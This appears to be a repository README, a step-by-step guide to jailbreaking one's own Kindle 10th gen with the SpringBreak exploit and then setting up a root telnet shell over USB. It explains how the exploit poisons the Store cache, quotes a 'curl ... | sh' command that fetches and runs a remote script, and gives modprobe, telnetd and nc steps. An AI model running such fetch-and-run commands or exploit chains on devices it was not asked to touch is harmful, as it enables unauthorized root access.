# Kindle Jailbreak + Shell-over-USB — Reusable Technique

A transferable playbook for jailbreaking a Kindle you own and turning it into an open
Linux device with a root shell over the USB cable. Written from a real run on a
**Kindle 10th gen (KT4), firmware 5.18.1.1.1**, but structured so it applies to future
devices. Only do this on hardware you own.

---

## Phase 0 — Identify the device (never skip)

Everything downstream depends on exact model + firmware. Gather:

| Fact | Where to find it |
|---|---|
| Model / generation | Settings > Device Options > Device Info, or the serial prefix |
| Codename (KT4, PW4, KT5, PW5...) | map from model; serial prefix also encodes it |
| Firmware version | Settings > Device Options > Device Info (e.g. 5.18.1.1.1) |
| Ad-supported ("Special Offers")? | Settings — if there is no "Special Offers" row, it is NOT ad-supported |
| Amazon account region | Manage Content & Devices (affects what you can toggle) |

Serial prefix → codename cheatsheet (extend as needed):
`G090` = KT4 (Kindle 10th gen 2019). Look up others on the MobileRead wiki.

---

## Phase 1 — Pick the right jailbreak (decision tree)

Check **kindlemodding.org** compatibility first; it is the source of truth. General map
as of the KT4 run:

- **WinterBreak** — older method; **patched on firmware 5.18.1+**. Skip on modern firmware.
- **AdBreak** — works 5.18.1–5.18.5 but **requires an ad-supported device** (Special Offers).
  No good if the device has no Special Offers row.
- **SpringBreak** (aka "WinterBreak3") — the modern, no-ads jailbreak.
  - KT4 / PW4 on 5.18.1.1.1
  - KT5 / PW5 on 5.19.2+
  - This is the one that worked for KT4 5.18.1.1.1.

Rule of thumb: on recent firmware with no Special Offers, **SpringBreak** is the match.
Always confirm your exact model+firmware is in the jailbreak's supported table before running.

---

## Phase 2 — Run the jailbreak (SpringBreak pattern)

SpringBreak exploits the privileged Store webview's `window.kindle.*` JS bridges to
poison the store cache and inject a shell command that runs `jb.sh`.

**Mechanism (why the two passes exist):**
- A **"filler" pass** creates ~5000 deeply-nested directories under
  `/.active_content_sandbox/store/resource/cachedResources/` on the USB drive. They exist
  only to be slow to delete, so the Kindle cannot purge the poisoned store cache before the
  payload fires.
- The payload (`index.html` in that cache) schedules a `kindle.todo.scheduleItems` SCFG SET
  that writes a command into `winmgr.vibrancyMode.pref.path`, then triggers it via
  `com.lab126.fts` → `com.lab126.winmgr` "vibrancyMode", running `curl -L kindlemodding.org/jb.sh | sh`.

**Steps:**
1. Download the SpringBreak binary for your OS from the official release.
2. Plug the Kindle (USB), let it mount. **Turn on Airplane/Wi-Fi-off** first if you want to be careful.
3. Run the binary's **fill** option (it writes the filler + poisoned cache to the mounted drive).
   - macOS note: feed the menu selection non-interactively if the TUI won't take stdin:
     `printf '3\n' | ./springbreak-darwin`
4. **Eject cleanly**: `diskutil eject /Volumes/Kindle` (macOS).
5. On the device: open the **Store**, then enable **Wi-Fi**. The exploit fires; the Kindle **restarts**.
   A restart = jailbreak landed.
6. **Cleanup pass**: delete the filler directories (deepest-first) and remove
   `.active_content_sandbox`. SpringBreak's own cleanup is slow over USB (~1 rmdir per USB sync);
   a deepest-first deleter is fine. After cleanup the drive is clean and the jailbreak persists.

Confirm success: `/mnt/us/documents/JAILBROKEN.txt` exists and `/mnt/us/libkh/bin/fbink` is present.

---

## Phase 3 — Post-jailbreak reality (the stack changed)

The old guides are legacy. On a modern jb (jb.sh 2.7.0):

- **KUAL is obsolete** ("does not work"). The launcher is now **Scriptlets**: drop any `.sh`
  into `/mnt/us/documents/` and it appears on the home screen as a "book"; tap to run **as root**.
- **MRPI is legacy** — replaced by **KPM** (Kindle Package Manager). Type in the home-screen
  search bar (Wi-Fi on):
  - `;kpm update`
  - `;kpm install <pkg>` / `;kpm launch <pkg>` / `;kpm uninstall <pkg>`
  - Repo: `repo.kindlemodding.org`. Known packages: `jobman`, `kompanion`, `koreader`, `kpm`, `kterm`.
- **OTA blocking** is handled by **Jobman** (`;kpm install jobman` → its "block updates" option),
  not by renaming firmware files. Keep Wi-Fi OFF except when installing, to avoid an OTA re-patch.
- **There is no SSH/USBNetwork package.** For a shell you either use on-device `kterm`,
  or build shell-over-USB yourself (Phase 4).

**Scriptlets run as root** — this is the lever for everything below.

---

## Phase 4 — Build a root shell over USB yourself

No SSH in firmware, but BusyBox ships `telnetd` + `udhcpd`, and the `g_ether` gadget module
is present. We swap the USB gadget from mass-storage to ethernet and run telnetd on it.

**4a. Recon** — tap `scriptlets/recon.sh` once (writes `/mnt/us/usbnet-recon.txt`). Confirm:
- scriptlets run as `uid=0(root)`
- BusyBox has `telnetd`, `udhcpd`, `ifconfig`/`ip`
- `/lib/modules/.../gadget/legacy/g_ether.ko` exists
- the USB device controller name in `/sys/class/udc/` (e.g. `ci_hdrc.0`)
- current gadget is the removable `g_mass_storage` (refcount 0 = safe to unload)

**4b. Bring-up** — tap `scriptlets/usbnet.sh`. It:
1. `modprobe -r g_mass_storage; modprobe g_ether` (fallback to `insmod` the `.ko`)
2. `ifconfig usb0 192.168.15.244/24 up`
3. runs `udhcpd` so the **host auto-configures** its new interface (no sudo needed)
4. runs `telnetd -l /bin/sh -b 192.168.15.244:23` — **bound to USB only**, not Wi-Fi

**4c. Host side (macOS):**
- The Kindle appears as an interface like `en7` ("RNDIS/Ethernet Gadget") and gets
  `192.168.15.200` via the Kindle's DHCP. `ping 192.168.15.244` should be ~1 ms.
- macOS has no `telnet` client. Use the included `mac/ksh.py` for clean one-shot commands,
  or `nc 192.168.15.244 23` for an interactive raw shell.
- Linux host: a `usb0`/`enx...` interface appears; same IPs.

**Reversibility:** the gadget swap is NOT persistent. A **reboot** restores normal USB
mass-storage. To restore without reboot from the shell:
`modprobe -r g_ether; modprobe g_mass_storage file=/dev/loop/0 stall=0 removable=1`.

**Security:** telnet is cleartext but bound to the USB link only (verify with
`netstat -ltn | grep :23` → shows only `192.168.15.244:23`). Do not bind it to `wlan0`.

---

## Phase 5 — Harden / extend

- **OTA safety:** keep Wi-Fi off unless installing; install Jobman and block updates.
  Delete any `update*.bin` / `update.bin.tmp.partial` from the drive root.
- **Real SSH:** cross-compile **dropbear** for `armv7l` (kernel 4.1.15 glibc) and drop the
  binary on `/mnt/us`; replace telnetd in `usbnet.sh` with dropbear + a generated hostkey.
- **Auto-start on boot:** instead of tapping `usbnet.sh`, add a persistent hook (e.g. a
  Jobman job, or an init/upstart entry) so USB-ethernet comes up automatically.
- **Projects:** KOReader (reader), a PNG dashboard pushed from a server, cron jobs via
  BusyBox `crond`, KOReader Lua plugins.

---

## Reusable assets in this repo

| File | Purpose |
|---|---|
| `scriptlets/recon.sh` | one-tap device recon → `/mnt/us/usbnet-recon.txt` |
| `scriptlets/usbnet.sh` | swap gadget to USB-ethernet + DHCP + telnetd (tap to run) |
| `mac/ksh.py` | host-side telnet client: `python3 ksh.py 'command'` (clean output) |
| `mac/kcmd` | thin wrapper: `./kcmd 'command'` |
| `device-notes/` | per-device records (IPs, quirks, exact firmware) |

---

## Gotchas learned (save future time)

- Ejecting the drive on the host returns the Kindle to its home screen but keeps the cable
  live — that is exactly the state you need to tap a scriptlet, then swap to ethernet.
- After swapping to ethernet, **do not re-enter USB drive mode**; it reloads mass-storage.
- The Kindle's telnet pty **echoes input and wraps at ~64 cols** — a dumb client shows noise.
  `ksh.py` sends `stty -echo` and slices output between random BEGIN/END markers to stay clean.
- `g_ether` presents to macOS as "RNDIS/Ethernet Gadget" but macOS binds its **CDC-ECM**
  config and DHCPs fine. No kext needed.
- Running a DHCP server on the Kindle (`udhcpd`) avoids needing `sudo` on the host to set an IP.
